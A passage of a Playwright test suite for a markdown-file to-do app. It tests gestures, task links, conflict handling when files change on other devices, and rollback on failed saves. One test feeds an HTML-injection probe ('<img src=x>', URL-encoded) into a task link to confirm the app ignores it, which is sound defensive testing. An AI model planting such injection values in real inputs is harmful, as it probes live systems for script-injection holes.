    works("the row is redrawn during a hold on the date"); fresh()
    x, y = mid(row_sel(3, "[data-g=date]")); ev("touchStart", x, y); page.wait_for_timeout(560); page.evaluate("() => { document.querySelector('.row[data-id=\"t-3\"]').remove(); }"); ev("touchMove", x, y - 40); ev("touchEnd")
    works("the row is removed during a date slide"); fresh()
    # Undo bar
    page.evaluate("() => { __todo.showUndo('First', () => {}); }"); page.wait_for_timeout(300); x, y = mid("#undo")
    ev("touchStart", x, y); ev("touchMove", x + 25, y); page.evaluate("() => { __todo.hideUndo(); __todo.render(); }"); ev("touchMove", x + 30, y); ev("touchEnd"); page.wait_for_timeout(300)
    page.evaluate("() => { __todo.showUndo('Second', () => {}); }"); page.wait_for_timeout(300)
    r = page.evaluate("() => { const u = document.querySelector('#undo'), c = getComputedStyle(u); return [c.translate, c.opacity, u.style.translate]; }")
    check("the Undo bar goes away during its swipe: the next one sits in its place", r[0] in ("none", "0px", "0px 0px") and r[1] == "1", r)
    x, y = mid("#undo"); ev("touchStart", x, y)
    for i in range(1, 8): ev("touchMove", x + i * 12, y)
    ev("touchEnd"); page.wait_for_timeout(450)
    check("…and swipes away", not page.evaluate("document.querySelector('#undo').classList.contains('on')"))
    works("the list still works after the Undo swipes"); fresh()
    # switching away without a lift-off
    for what, js in (("another app or a screen lock", "() => { Object.defineProperty(document, 'visibilityState', { value:'hidden', configurable:true }); Object.defineProperty(document, 'hidden', { value:true, configurable:true }); document.dispatchEvent(new Event('visibilitychange')); delete document.visibilityState; delete document.hidden; document.dispatchEvent(new Event('visibilitychange')); }"),):
        x, y = mid(row_sel(2, ".ttl")); f0 = dict(fg.files()); ev("touchStart", x, y); page.wait_for_timeout(750); ev("touchMove", x, y + 100); page.evaluate(js); st = state()
        check(f"a drag ends when switching to {what}; nothing is moved", not st["dragging"] and st["ph"] == 0 and fg.files() == f0, st); ev("touchCancel")
        check("…written to the Diagnostics log", "gesture" in log(), log()[-300:]); works("…and everything works after coming back"); fresh()
        x, y = mid(row_sel(2, "[data-g=date]")); ev("touchStart", x, y); page.wait_for_timeout(560); ev("touchMove", x, y - 60); page.evaluate(js); st = state()
        check(f"a date slide ends when switching to {what}; the date stays", not st["gesture"] and not st["bubble"] and page.evaluate("__todo.get('t-2').due") == "2026-12-30", st); ev("touchCancel"); works("…and everything works after coming back (date)"); fresh()
    # the end never arrives at all
    page.evaluate("""() => { const n = document.querySelector('.row[data-id="t-2"] .ttl'), r = n.getBoundingClientRect(), t = new Touch({ identifier:1, target:n, clientX:r.left + 5, clientY:r.top + 5 });
        n.dispatchEvent(new TouchEvent('touchstart', { bubbles:true, touches:[t], targetTouches:[t], changedTouches:[t] })); }"""); page.wait_for_timeout(750)
    check("(a touch whose end never arrives: the drag is on)", state()["dragging"])
    x, y = mid(row_sel(6, ".ttl")); ev("touchStart", x, y); st = state(); ev("touchEnd"); page.wait_for_timeout(300)
    check("the next touch resets it", not st["dragging"] and st["ph"] == 0, st); page.evaluate("() => { __todo.closeDrawer(true); }"); check("…logged too", "gesture" in log(), log()[-300:])
    works("…and everything works again")
    # a normal drag and a pull still work
    fresh(); x, y = mid(row_sel(1, ".ttl")); h = page.evaluate("document.querySelector('.row').getBoundingClientRect().height"); ev("touchStart", x, y); page.wait_for_timeout(700)
    for i in range(1, 11): ev("touchMove", x, y + h * 2.4 * i / 10); page.wait_for_timeout(40)
    ev("touchEnd"); page.wait_for_timeout(700); order = page.evaluate("[...document.querySelectorAll('.row')].map(r => r.dataset.id)")
    check("a normal drag still moves the task", order.index("t-1") == 2, order)
    x, y = mid(row_sel(3, ".ttl")); ev("touchStart", x, y); ev("touchMove", x, y + 40); ev("touchMove", x, y + 60); page.evaluate(redraw); ev("touchMove", x, y + 80); ev("touchEnd"); page.wait_for_timeout(300)
    check("a pull whose row is redrawn doesn't stay open", page.evaluate("document.querySelector('#ptr').getBoundingClientRect().height") < 1)
    check("no page errors", not errors, errors[:3]); ctx.close()



def test_tasklink(browser):
    print("\n[link] R3-6, R3-7: a link opens a task and changes nothing; reminder popups off on this device")
    files = {"a.md": r3_fm("t-a", "Water plants", "due: 2026-12-27\nremind: 2026-12-26 08:00\nrepeat: weekly\n"), "b.md": r3_fm("t-b", "Other", order=2)}
    ctx, page, errors, fg = r3_open(browser, files, fields=False)
    f0 = dict(fg.files()); page.evaluate("() => { document.querySelector('#modal-bg').classList.contains('on') && __todo.closeModal?.(); }")
    page.goto(APP + "#task=t-a"); page.wait_for_timeout(900)
    check("open already: the link opens the task, the address is clean again", page.evaluate("__todo.S.editing") == "t-a" and "#" not in page.url, (page.evaluate("__todo.S.editing"), page.url))
    page.goto(APP + "?x=1#task=t-b"); page.wait_for_function("__todo.S.editing === 't-b'", timeout=8000)
    check("a fresh start with the link opens the task once loaded", True)
    page.fill("#f-title", "Other edited"); page.goto(APP + "?x=1#task=t-a"); page.wait_for_timeout(300)
    check("unsaved changes: the open task stays", page.evaluate("__todo.S.editing") == "t-b" and page.input_value("#f-title") == "Other edited" and "first" in page.inner_text("#toast"), page.inner_text("#toast"))
    page.evaluate("() => __todo.closeDrawer(true)")
    page.goto(APP + "#task=t-nope"); page.wait_for_timeout(700); check("an unknown id: says so", "isn’t in this folder" in page.inner_text("#toast"), page.inner_text("#toast"))
    page.goto(APP + "#task=%3Cimg%20src=x%3E"); page.wait_for_timeout(200); check("odd ids are ignored; nothing was written by any link", page.evaluate("__todo.S.editing") is None and fg.files() == f0)
    page.evaluate("() => { localStorage.setItem('todo.remindPopups', 'false'); __todo.S.rmdQueue = []; }"); page.reload(); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill")
    fg.ext_edit("b.md", files["b.md"].replace("order:", "remind: %s\norder:" % page.evaluate("(() => { const d = new Date(Date.now() - 60000), z = n => String(n).padStart(2, '0'); return `${d.getFullYear()}-${z(d.getMonth()+1)}-${z(d.getDate())} ${z(d.getHours())}:${z(d.getMinutes())}`; })()")))
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(11000)
    pop = lambda: page.locator("#modal-bg.on").count()
    check("popups off on this device: none appear", pop() == 0)
    page.click("#app-menu"); page.locator("#pop button", has_text="Settings").click(); check("…the setting shows it", not page.is_checked("#m-rmdpop")); page.check("#m-rmdpop"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(11500)
    check("turned on again: the popup comes", pop() == 1 and "Other" in page.inner_text("#modal"), page.inner_text("#modal") if pop() else "")
    check("no page errors", not errors, errors[:3]); ctx.close()


# ---------------------------------------------------------------- R4-8: Done, dates and tags on a file that changed elsewhere
class R48Folder:
    """The app on one of the three stores, with a way to change files behind its back. HTA never checks by itself here."""
    def __init__(self, browser, kind, files):
        self.kind, self.fg = kind, None
        if kind == "onedrive":
            self.ctx, self.page, self.errors, self.fg = r3_open(browser, files)
            return
        init = CLOCK_JS % "2026-12-25T10:00:00" + ls_init(**{"todo.source": "demo", "todo.pollMs": 86400000, "todo.list": "", "todo.view2": "list"})
        self.ctx, self.page, self.errors = new_page(browser, init=init, tz="UTC")
        self.page.goto(APP); self.page.wait_for_selector(".row")
        files = {**files, "_todo.json": '{\n  "format": 6,\n  "folders": []\n}\n'}
        self.page.evaluate("""async ([kind, files]) => {
          if (kind === 'demo'){ const st = new __todo.MemStore(files); window.__put = async (n, s) => { s == null ? st.files.delete(n) : st.files.set(n, { text:s, version:'x' + Math.random() }); };
            window.__text = async n => st.files.get(n)?.text ?? null; window.__names = async () => [...st.files.keys()]; return __todo.useStore(st); }
          const root = await navigator.storage.getDirectory(), d = await root.getDirectoryHandle('r48-' + Math.random().toString(36).slice(2), { create:true });
          window.__put = async (n, s) => { if (s == null) return d.removeEntry(n); const w = await (await d.getFileHandle(n, { create:true })).createWritable(); await w.write(s); await w.close(); };
          window.__text = async n => { try { return await (await (await d.getFileHandle(n)).getFile()).text(); } catch { return null; } };
          window.__names = async () => { const o = []; for await (const k of d.keys()) o.push(k); return o; };
          for (const [n, s] of Object.entries(files)) await __put(n, s);
          await new Promise(r => setTimeout(r, 20));
          return __todo.useStore(new __todo.FsStore(d)); }""", [kind, files])
        self.page.wait_for_timeout(200)

    def text(self, n):
        return self.fg.files().get(n) if self.fg else self.page.evaluate("n => __text(n)", n)

    def names(self):
        return [n for n in (self.fg.files() if self.fg else self.page.evaluate("() => __names()")) if n.endswith(".md")]

    def put(self, n, s):
        """another device saves (s = None: deletes) this file"""
        if self.fg:
            self.fg.ext_delete(n) if s is None else self.fg.ext_edit(n, s)
        else:
            self.page.evaluate("async ([n, s]) => { await new Promise(r => setTimeout(r, 15)); await __put(n, s); }", [n, s])

    def sub(self, n, a, b):
        s = self.text(n)
        assert a in s, (n, a, s)
        self.put(n, s.replace(a, b))

    def js(self, code, arg=None):
        return self.page.evaluate("async a => { const T = __todo, g = T.get; " + code + " }", arg)

    def done(self, i):
        r = self.js("const r = await T.toggleDone(g(a)); return r;", i); self.page.wait_for_timeout(60); return r

    def undo(self):
        self.page.evaluate("() => document.querySelector('#undo-btn').click()"); self.page.wait_for_timeout(450)

    def box(self):
        return self.page.locator("#modal-bg.on").count() == 1 and "Changed elsewhere" in self.page.inner_text("#modal")

    def toast(self):
        return self.page.inner_text("#toast")

    def memory_matches(self):
        """what HTA shows is what the files say"""
        return self.js("""const bad = []; for (const t of T.all()){ const x = T.parseTask(t.file, (await T.S.store.read(t.file)).text, '');
          for (const k of ['status', 'completed', 'due', 'remind', 'repeat', 'series', 'collections', 'title', 'body']) if (JSON.stringify(x[k]) !== JSON.stringify(t[k])) bad.push(t.file + ' ' + k); } return bad;""")


def test_r48_done_elsewhere(browser):
    print("\n[40] R4-8: Done, dates and tags on a file that was changed elsewhere")
    F = r3_fm
    DAILY = "due: 2026-12-25\nremind: 2026-12-25 09:00 due+0@09:00\nrepeat: daily\n"
    SUB = "parent: t-p\ndue: 2026-12-25\nremind: 2026-12-25 08:00 due+0@08:00\n"

    # the pure parts
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo"}))
    page.goto(APP); page.wait_for_selector(".row")
    cb = lambda *a: page.evaluate("a => __todo.checksBack(...a)", list(a))
    check("notes: only the ticked lines go back, text from elsewhere stays", cb("- [ ] a\n- [x] b\n", "- [x] a\n- [x] b\n", "new\n- [x] a\n- [x] b\nmore\n") == "new\n- [ ] a\n- [x] b\nmore\n")
    check("notes: a ticked line that was removed elsewhere stays removed", cb("- [ ] a\n- [ ] b\n", "- [x] a\n- [x] b\n", "- [x] b\n") == "- [ ] b\n")
    rm = lambda *a: page.evaluate("a => __todo.remindMerge(...a)", list(a))
    check("reminders: unchanged elsewhere = exactly the new list", rm(["2026-12-26 09:00"], ["2026-12-26 09:00"], ["2026-12-28 09:00"]) == ["2026-12-28 09:00"])
    check("reminders: one dismissed elsewhere still moves, another one stays", rm(["2026-12-26", "2026-12-30"], ["2026-12-26 09:00", "2026-12-30"], ["2026-12-28 09:00", "2026-12-30"]) == ["2026-12-30", "2026-12-28 09:00"])
    check("reminders: one added elsewhere is kept", rm(["2026-12-26 09:00", "2027-01-05"], ["2026-12-26 09:00"], []) == ["2027-01-05"])
    ctx.close()

    for kind in ("demo", "local", "onedrive"):
        k = f"{kind}:"
        # ---- the case that started this: a subtask's reminder dismissed elsewhere, then Done on the daily task
        files = {"p.md": F("t-p", "Daily", DAILY, "- [x] a\n"), "s.md": F("t-s", "Sub", SUB, "sub notes\n", status="done"), "o.md": F("t-o", "Other")}
        f = R48Folder(browser, kind, files)
        f.sub("s.md", "remind: 2026-12-25 08:00 due", "remind: 2026-12-25 due")
        before = {n: f.text(n) for n in files}
        ok = f.done("t-p"); s, p = f.text("s.md"), f.text("p.md")
        check(f"{k} subtask dismissed elsewhere, then Done: no box, both roll on", ok is True and not f.box() and "due: 2026-12-26" in p and "- [ ] a" in p and "due: 2026-12-26" in s
              and "status: open" in s and "remind: 2026-12-26 08:00 due+0@08:00" in s, (ok, p, s))
        f.undo()
        check(f"{k} …Undo gives the files from just before Done, dismissed reminder included", {n: f.text(n) for n in files} == before, (before, f.text("s.md"), f.text("p.md")))
        check(f"{k} …and the screen shows what the files say", f.memory_matches() == [], f.memory_matches())

        # ---- notes, title and a new key from elsewhere on the main task
        f.sub("p.md", "title: Daily\n", "title: Daily, renamed\n"); f.sub("p.md", "- [x] a\n", "- [x] a\n- [x] added elsewhere\n"); f.sub("p.md", "repeat: daily\n", "repeat: daily\nmood: good # mine\n")
        before = f.text("p.md"); ok = f.done("t-p"); p = f.text("p.md")
        check(f"{k} title, notes and an unknown key from elsewhere are kept", ok is True and "title: Daily, renamed" in p and "- [ ] added elsewhere" in p and "mood: good # mine" in p and "due: 2026-12-26" in p, p)
        f.sub("p.md", "- [ ] added elsewhere", "- [ ] added elsewhere\nand a line after Done"); f.undo(); p = f.text("p.md")
        check(f"{k} Undo after yet another edit: Done is taken back, that edit stays", "due: 2026-12-25" in p and "- [x] added elsewhere\nand a line after Done" in p and not f.box(), p)

        # ---- never twice: the other device did it first
        f.js("await T.poll(true)"); f.sub("p.md", "due: 2026-12-25\n", "due: 2026-12-26\n"); before = {n: f.text(n) for n in files}
        ok = f.done("t-p")
        check(f"{k} already moved on by another device: HTA stops, says so, writes nothing", ok is False and {n: f.text(n) for n in files} == before and "was moved to" in f.toast() and "nothing was marked done" in f.toast(), (ok, f.toast()))
        check(f"{k} …and shows the new version", f.memory_matches() == [] and f.js("return g('t-p').due") == "2026-12-26", f.memory_matches())
        f.sub("o.md", "status: open", "status: done\ncompleted: 2026-12-24"); before = f.text("o.md"); ok = f.done("t-o")
        check(f"{k} one-time task already done elsewhere: the same", ok is False and f.text("o.md") == before and "already done elsewhere" in f.toast(), (ok, f.toast()))

        # ---- deleted elsewhere
        f.js("await T.poll(true)"); f.put("s.md", None); ok = f.done("t-p")
        check(f"{k} a subtask deleted elsewhere is skipped, Done goes on", ok is True and "due: 2026-12-27" in f.text("p.md") and f.text("s.md") is None and f.js("return !g('t-s')"), (ok, f.names()))
        f.js("T.hideUndo()"); f.put("p.md", None); ok = f.done("t-p")
        check(f"{k} the main task deleted elsewhere: HTA stops and says so", ok is False and "was deleted elsewhere" in f.toast() and "p.md" not in f.names() and f.js("return !g('t-p')"), (ok, f.toast()))
        check(f"{k} no page errors (1)", not f.errors, f.errors[:3])
        if f.fg: check(f"{k} never wrote without If-Match (1)", not f.fg.violations, f.fg.violations[:3])
        f.ctx.close()

        # ---- one-time tasks: new things under it; Check all
        f = R48Folder(browser, kind, {"a.md": F("t-a", "One time", "", "notes\n"), "b.md": F("t-b", "Two subs"), "b1.md": F("t-b1", "Sub one", "parent: t-b\n"), "b2.md": F("t-b2", "Sub two", "parent: t-b\n", "- [ ] x\n"), "e.md": F("t-e", "Both edit")})
        f.sub("a.md", "notes\n", "notes\n- [ ] new line\n"); before = f.text("a.md")
        f.js("window.__r = null; T.toggleDone(g('t-a')).then(r => { window.__r = r; })"); f.page.wait_for_selector("#modal [data-a=one]", timeout=4000)
        check(f"{k} an unchecked line added elsewhere: nothing written, the usual question comes up", f.text("a.md") == before and "1 unchecked checklist item" in f.page.inner_text("#modal") and not f.box())
        f.page.click("#modal [data-a=one]"); f.page.wait_for_timeout(300); a = f.text("a.md")
        check(f"{k} …Check only this: done, the new line stays unchecked", f.page.evaluate("window.__r") is True and "status: done" in a and "- [ ] new line" in a, a)
        f.sub("b2.md", "- [ ] x\n", "- [ ] x\nfrom elsewhere\n"); f.sub("b.md", "title: Two subs", "title: Two subs!"); before = {n: f.text(n) for n in ("b.md", "b1.md", "b2.md")}
        f.js("T.toggleDone(g('t-b'))".replace("T.toggleDone", "void T.toggleDone")); f.page.wait_for_selector("#modal [data-a=all]"); check_all(f.page); f.page.wait_for_timeout(500)
        b = {n: f.text(n) for n in before}
        check(f"{k} Check all with two files changed elsewhere: all done, their edits kept", not f.box() and all("status: done" in x for x in b.values()) and "Two subs!" in b["b.md"] and "- [x] x\nfrom elsewhere" in b["b2.md"], b)
        f.undo()
        check(f"{k} …Undo: every file as just before Done", {n: f.text(n) for n in before} == before, f.text("b2.md"))

        # ---- a save that fails halfway leaves every file as it was
        fail = """const st = T.S.store, w = st.write; window.__n = 0; st.write = function(p, ...x){ if (p === a){ window.__n++; throw new Error('disk full'); } return w.call(this, p, ...x); }; window.__fix = () => { st.write = w; };"""
        f.js(fail, "b2.md"); f.js("void T.toggleDone(g('t-b'))"); f.page.wait_for_selector("#modal [data-a=all]"); check_all(f.page); f.page.wait_for_timeout(600)
        check(f"{k} the third file can't be saved: the first two go back, and HTA says nothing was marked done", {n: f.text(n) for n in before} == before and "nothing was marked done" in f.toast() and f.page.evaluate("window.__n") == 1, (f.toast(), f.text("b.md")))
        check(f"{k} …the screen too", f.memory_matches() == [], f.memory_matches()); f.js("__fix()")
        busy = """const st = T.S.store, w = st.write; window.__n = 0; st.write = async function(p, ...x){ if (p === a){ window.__n++; throw new T.ConflictError(p); } return w.call(this, p, ...x); }; window.__fix = () => { st.write = w; };"""
        f.js(busy, "b1.md"); f.js("void T.toggleDone(g('t-b'))"); f.page.wait_for_selector("#modal [data-a=all]"); check_all(f.page); f.page.wait_for_timeout(600)
        check(f"{k} a file that keeps changing: two tries, then everything goes back", {n: f.text(n) for n in before} == before and "keeps changing elsewhere" in f.toast() and f.page.evaluate("window.__n") == 2 and not f.box(), (f.toast(), f.page.evaluate("window.__n")))
        f.js("__fix()")

        # ---- the box stays where a person has to choose
        f.js("T.openDrawer('t-e')"); f.page.wait_for_selector("#drawer.open"); f.put("e.md", f.text("e.md") + "their notes\n")
        f.js("T.S.editor.setMarkdown('my notes')"); f.page.click("#d-save"); f.page.wait_for_timeout(500)
        check(f"{k} the same notes edited in two places: the box still asks", f.box()); f.page.click("#modal [data-a=reload]"); f.page.wait_for_timeout(300)
        real = [e for e in f.errors if "disk full" not in e]; check(f"{k} no page errors (2)", not real, real[:3])      # "disk full" = the failure made above
        if f.fg: check(f"{k} never wrote without If-Match (2)", not f.fg.violations, f.fg.violations[:3])
        f.ctx.close()

        # ---- keep copies
        f = R48Folder(browser, kind, {"c.md": F("t-c", "Report", "due: 2026-12-25\nrepeat: daily, keep copies\n", "text\n"), "c1.md": F("t-c1", "Part", "parent: t-c\n", "part notes\n", status="done")})
        f.sub("c.md", "text\n", "text\nfrom elsewhere\n"); f.sub("c1.md", "part notes\n", "part notes, newer\n"); before = {n: f.text(n) for n in ("c.md", "c1.md")}
        ok = f.done("t-c"); new = [n for n in f.names() if n not in before]; c = f.text("c.md")
        check(f"{k} keep copies: the original is done and the copies have the newest text", ok is True and "status: done" in c and "repeat:" not in c and "from elsewhere" in c and len(new) == 2
              and any("from elsewhere" in f.text(n) and "due: 2026-12-26" in f.text(n) and "repeat: daily, keep copies" in f.text(n) for n in new) and any("part notes, newer" in f.text(n) for n in new), (ok, new, c))
        f.undo()
        check(f"{k} …Undo: the copies are gone, the original is as just before Done", sorted(f.names()) == sorted(before) and {n: f.text(n) for n in before} == before, (f.names(), f.text("c.md")))
        f.js("""const st = T.S.store, w = st.create; let n = 0; st.create = async function(p, ...x){ if (p.endsWith('.md') && !p.startsWith('.') && ++n === 2) throw new Error('disk full'); return w.call(this, p, ...x); }; window.__fix = () => { st.create = w; };""")
        ok = f.done("t-c"); f.js("__fix()")
        check(f"{k} the second copy can't be created: the first one and Done go back", ok is False and sorted(f.names()) == sorted(before) and {n: f.text(n) for n in before} == before and f.memory_matches() == [], (ok, f.names(), f.toast()))
        real = [e for e in f.errors if "disk full" not in e]; check(f"{k} no page errors (3)", not real, real[:3])      # "disk full" = the failure made above
        f.ctx.close()

        # ---- dates, tags and Active from the list
        f = R48Folder(browser, kind, {"d.md": F("t-d", "Dated", "collections: [home]\ndue: 2026-12-27\nremind: 2026-12-26 09:00 due-1@09:00\n", "n\n", order=1), "r.md": F("t-r", "Reminded", "remind: 2026-12-28 17:00\n", order=2)})
        f.put("d.md", f.text("d.md") + "elsewhere\n"); f.js("await T.setDate(g('t-d'), 'due', '2026-12-30')"); d = f.text("d.md")
        check(f"{k} due date after an edit elsewhere: no box, the edit is kept, the reminder follows", not f.box() and d.endswith("elsewhere\n") and "due: 2026-12-30" in d and "remind: 2026-12-29 09:00 due-1@09:00" in d, d)
        f.js("T.hideUndo()"); f.sub("d.md", "due: 2026-12-30", "due: 2027-01-15"); before = f.text("d.md"); f.js("await T.setDate(g('t-d'), 'due', '2026-12-31')")
        check(f"{k} the same date changed in both places: the last tap wins", "due: 2026-12-31" in f.text("d.md"), f.text("d.md")); f.undo()
        check(f"{k} …and Undo brings the other one back", f.text("d.md") == before, (before, f.text("d.md")))
        f.put("d.md", f.text("d.md").replace("title: Dated", "title: Dated 2").replace("[home]", "[home, theirs]")); f.js("await T.setTags(g('t-d'), ['home', 'mine'], 'mine')"); d = f.text("d.md")
        check(f"{k} tags: the last tap wins, the new title is kept", "collections: [home, mine]" in d and "title: Dated 2" in d and not f.box(), d); f.undo()
        check(f"{k} …and Undo brings their tags back", "collections: [home, theirs]" in f.text("d.md"), f.text("d.md"))
        f.sub("r.md", "remind: 2026-12-28 17:00", "remind: 2026-12-28"); f.js("await T.setDate(g('t-r'), 'remind', '2026-12-30', ['2026-12-28 17:00'])")
        check(f"{k} a remind date moved after it was dismissed elsewhere: one reminder, on the new date", "remind: 2026-12-30 17:00\n" in f.text("r.md"), f.text("r.md"))
        f.put("r.md", f.text("r.md") + "x\n"); f.js("await T.toggleActive(g('t-r'))")
        check(f"{k} Active after an edit elsewhere: no box, both kept", "status: active" in f.text("r.md") and f.text("r.md").endswith("x\n") and not f.box(), f.text("r.md"))
        f.put("r.md", f.text("r.md") + "y\n"); f.js("T.setDate(g('t-r'), 'due', '2027-01-02'); T.setDate(g('t-r'), 'due', '2027-01-03'); await T.setTags(g('t-r'), ['q'])"); r = f.text("r.md")
        check(f"{k} quick taps in a row after an edit elsewhere: all of them land", "due: 2027-01-03" in r and "collections: [q]" in r and r.endswith("x\ny\n") and f.memory_matches() == [], (r, f.memory_matches()))
        check(f"{k} no page errors (4)", not f.errors, f.errors[:3])
        if f.fg: check(f"{k} never wrote without If-Match (4)", not f.fg.violations, f.fg.violations[:3])
        f.ctx.close()

    # ---- OneDrive only: moved elsewhere, no extra requests, a double tap, the open editor
    files = {"p.md": F("t-p", "Daily", DAILY), "s.md": F("t-s", "Sub", SUB), "Home/h.md": F("t-h", "House")}
    ctx, page, errors, fg = r3_open(browser, files, folders=("Home", "Work"))
    reqs = []; page.on("request", lambda r: reqs.append((r.method, r.url.split("/v1.0")[-1])) if "graph.microsoft" in r.url else None)
    page.evaluate("async () => { await __todo.toggleDone(__todo.get('t-p')); }"); page.wait_for_timeout(200)
    check("nothing changed elsewhere: two files, two requests, as before", [m for m, _ in reqs] == ["PUT", "PUT"], reqs)
    page.evaluate("async () => { const t = __todo.get('t-p'); await Promise.all([__todo.toggleDone(t), __todo.toggleDone(t)]); }"); page.wait_for_timeout(200)
    check("a double tap on a repeating task moves it one date, not two", "due: 2026-12-27" in fg.files()["p.md"] and "due: 2026-12-27" in fg.files()["s.md"], fg.files()["p.md"])
    fg.ext_move("Home/h.md", "Work"); fg.ext_edit("Work/h.md", fg.files()["Work/h.md"] + "x\n")
    page.evaluate("async () => { await __todo.toggleDone(__todo.get('t-h')); }"); page.wait_for_timeout(300)
    check("moved to another folder elsewhere: Done finds it there", "status: done" in fg.files().get("Work/h.md", "") and "Home/h.md" not in fg.files(), list(fg.files()))
    page.evaluate("() => __todo.openDrawer('t-s')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    fg.ext_edit("s.md", fg.files()["s.md"] + "theirs\n"); page.evaluate("async () => { await __todo.toggleDone(__todo.get('t-p')); }"); page.wait_for_timeout(300)
    check("a clean open editor shows the newest version after Done", "theirs" in page.evaluate("__todo.S.editor.getMarkdown()") and page.input_value("#f-due") == "2026-12-28", page.input_value("#f-due"))
    fg.ext_edit("s.md", fg.files()["s.md"] + "more\n"); page.evaluate("() => __todo.S.editor.setMarkdown('typed here')")
    page.evaluate("async () => { await __todo.setDate(__todo.get('t-s'), 'due', '2027-01-09'); }"); page.wait_for_timeout(300)
    check("unsaved typing + a date from the list + an edit elsewhere: the date is saved, the banner is up", "due: 2027-01-09" in fg.files()["s.md"] and "more" in fg.files()["s.md"] and page.locator("#d-banner.on").count() == 1, fg.files()["s.md"])
    page.click("#d-save"); page.wait_for_timeout(400)
    check("…and Save asks instead of dropping their notes", "Changed elsewhere" in page.inner_text("#modal") and "more" in fg.files()["s.md"])
    check("never wrote without If-Match", not fg.violations, fg.violations[:3]); check("no page errors", not errors, errors[:3])
    ctx.close()

    # ---- the connection drops after the first of two files
    ctx, page, errors, fg = r3_open(browser, {"p.md": F("t-p", "Daily", DAILY), "s.md": F("t-s", "Sub", SUB)})
    sent = []
    def drop(route, req):
        if req.method != "PUT": return route.fallback()
        sent.append(req.url); route.fallback() if len(sent) == 1 else route.abort()
    page.route("https://graph.microsoft.com/**", drop); old = fg.files()["s.md"]
    ok = page.evaluate("async () => await __todo.toggleDone(__todo.get('t-p'))"); page.wait_for_timeout(200)
    check("offline halfway: HTA says which task was saved and couldn't be put back", ok is False and "Only partly saved" in page.inner_text("#toast") and "Daily" in page.inner_text("#toast") and fg.files()["s.md"] == old, page.inner_text("#toast"))
    check("…and the screen shows what the files say", page.evaluate("[__todo.get('t-p').due, __todo.get('t-s').due]") == ["2026-12-26", "2026-12-25"] and "due: 2026-12-26" in fg.files()["p.md"])
    ctx.close()

    # ---- two devices press Done on the same daily task
    ctx, page, errors, fg = r3_open(browser, {"p.md": F("t-p", "Daily", DAILY), "s.md": F("t-s", "Sub", SUB)})
    c2, p2, e2 = new_page(browser, init=CLOCK_JS % "2026-12-25T10:00:00" + TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 60000, "todo.everSignedIn": True, "todo.list": ""}), tz="UTC")
    fg.install(p2); p2.goto(APP); p2.wait_for_function("__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill")
    for x in (page, p2): x.evaluate("async () => { await __todo.toggleDone(__todo.get('t-p')); }"); x.wait_for_timeout(200)
    check("Done on the same daily task on two devices moves it forward once", "due: 2026-12-26" in fg.files()["p.md"] and "due: 2026-12-26" in fg.files()["s.md"] and "was moved to" in p2.inner_text("#toast"), (fg.files()["p.md"], p2.inner_text("#toast")))
    check("no page errors on either", not errors and not e2, (errors[:2], e2[:2]))
    c2.close(); ctx.close()


# ---------------------------------------------------------------- R4-12: Done on a repeating task shows that it worked
def test_r412_done_shown(browser):
    print("\n[41] R4-12: after Done on a repeating task: a checkmark and the new date, for a moment")
    F = r3_fm
    files = {"w.md": F("t-w", "Walk", "due: 2026-12-25\nrepeat: daily\n"), "s.md": F("t-s", "Stretch", "parent: t-w\ndue: 2026-12-25\n"), "b.md": F("t-b", "Bins", "due: 2026-12-26\n", order=2),
             "c.md": F("t-c", "Report", "due: 2026-12-25\nrepeat: daily, keep copies\n", order=3), "o.md": F("t-o", "Once", "due: 2026-12-25\n", order=4)}
    look = """i => { const r = document.querySelector(`.row[data-id="${i}"]`); if (!r) return null; const d = r.querySelector('.row-date');
      return { mark: !!r.querySelector('.ck-rolled'), box: r.querySelector('.box')?.textContent, hi: r.classList.contains('row-rolled'), date: d?.innerText.trim(), color: getComputedStyle(d).backgroundColor, sec: r.dataset.sec || '', sub: r.classList.contains('sub') }; }"""
    order = "() => [...document.querySelectorAll('#rows .row .ttl')].map(e => e.textContent.trim().replace('↻', ''))"
    # clicks and looks happen inside the page, so a busy computer can't make them miss the half second
    page_js = "window.__look = " + look + "; window.__order = " + order + "; window.__wait = ms => new Promise(r => setTimeout(r, ms)); window.__tick = i => document.querySelector(`.row[data-id=\"${i}\"] .ck`).click();"
    slow = "() => { const st = __todo.S.store, w = st.write; st.write = async function(...a){ await __wait(900); return w.apply(this, a); }; }"
    for phone in (False, True):
        k = "phone:" if phone else "PC:"
        ctx, page, errors, fg = r3_open(browser, files, phone=phone); page.evaluate("() => { " + page_js + " }")
        page.evaluate("() => { __todo.S.expanded.add('t-w'); __todo.render(); }"); was = page.evaluate(order)
        ck = lambda i: page.locator(f'.row[data-id="{i}"] .ck')
        w, s, b, now = page.evaluate("async () => { __tick('t-w'); await __wait(60); const r = [__look('t-w'), __look('t-s'), __look('t-b'), __order()]; __tick('t-w'); await __wait(60); __tick('t-w'); return r; }")
        check(f"{k} right after the click: a checkmark, the new date highlighted, the row still there", w["mark"] and w["box"] == "✓" and w["hi"] and w["date"].endswith("12/26") and now == was, (w, now))
        check(f"{k} the subtask that moved along: its new date highlighted, no checkmark", s["hi"] and not s["mark"] and s["date"].endswith("12/26"), s)
        check(f"{k} other tasks aren't marked", not b["hi"]); page.wait_for_timeout(300)
        check(f"{k} more clicks right away do nothing: one date, not two", "due: 2026-12-26" in fg.files()["w.md"] and "due: 2026-12-26" in fg.files()["s.md"], fg.files()["w.md"])
        page.wait_for_timeout(500); w = page.evaluate(look, "t-w")
        check(f"{k} after a moment the row looks normal again", not w["mark"] and not w["hi"] and w["box"] == "" and w["date"].endswith("12/26"), w)
        on, w = page.evaluate("async () => { __todo.hideUndo(); __tick('t-w'); for (let n = 0; n < 40 && !document.querySelector('#undo.on'); n++) await __wait(10); const a = __look('t-w'); document.querySelector('#undo-btn').click(); return [a, __look('t-w')]; }"); page.wait_for_timeout(400)
        check(f"{k} then a click counts again, and Undo takes the mark away at once", "due: 2026-12-26" in fg.files()["w.md"] and on["mark"] and on["date"].endswith("12/27") and not w["mark"] and w["date"].endswith("12/26"), (on, w))

        # keep copies: the copy takes the original's place and shows it
